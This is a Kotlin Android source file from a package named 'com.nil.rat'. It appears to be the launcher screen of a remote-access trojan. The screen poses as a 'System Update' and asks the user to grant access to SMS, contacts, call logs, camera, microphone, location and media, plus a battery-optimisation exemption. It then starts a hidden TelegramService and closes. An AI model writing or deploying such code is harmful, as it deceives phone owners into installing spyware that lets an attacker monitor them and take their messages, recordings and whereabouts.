package com.nil.rat

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {
    private val PERMS = mutableListOf(
        Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
        Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION
    ).apply {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            add(Manifest.permission.READ_MEDIA_IMAGES); add(Manifest.permission.READ_MEDIA_VIDEO); add(Manifest.permission.READ_MEDIA_AUDIO)
        } else {
            add(Manifest.permission.READ_EXTERNAL_STORAGE); add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
        }
    }.toTypedArray()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(50, 150, 50, 150) }
        layout.addView(TextView(this).apply { text = "System Update\n\nPlease allow permissions and battery exemption."; textSize = 16f; textAlignment = TextView.TEXT_ALIGNMENT_CENTER })
        layout.addView(Button(this).apply { text = "1. Permissions"; setOnClickListener { reqPerms() } })
        layout.addView(Button(this).apply { text = "2. Battery Exemption"; setOnClickListener {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS); i.data = Uri.parse("package:$packageName"); startActivity(i)
            }
        } })
        layout.addView(Button(this).apply { text = "3. Start Service"; setOnClickListener { startServiceAndClose() } })
        setContentView(layout)
    }

    private fun reqPerms() {
        val need = PERMS.filter { ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED }
        if (need.isNotEmpty()) ActivityCompat.requestPermissions(this, need.toTypedArray(), 1001)
        else Toast.makeText(this, "All granted", Toast.LENGTH_SHORT).show()
    }

    override fun onRequestPermissionsResult(r: Int, p: Array<out String>, g: IntArray) {
        super.onRequestPermissionsResult(r, p, g)
        if (r == 1001) startServiceAndClose()
    }

    private fun startServiceAndClose() {
        val i = Intent(this, TelegramService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i) else startService(i)
        Toast.makeText(this, "Service Started.", Toast.LENGTH_SHORT).show()
        finish()
    }
}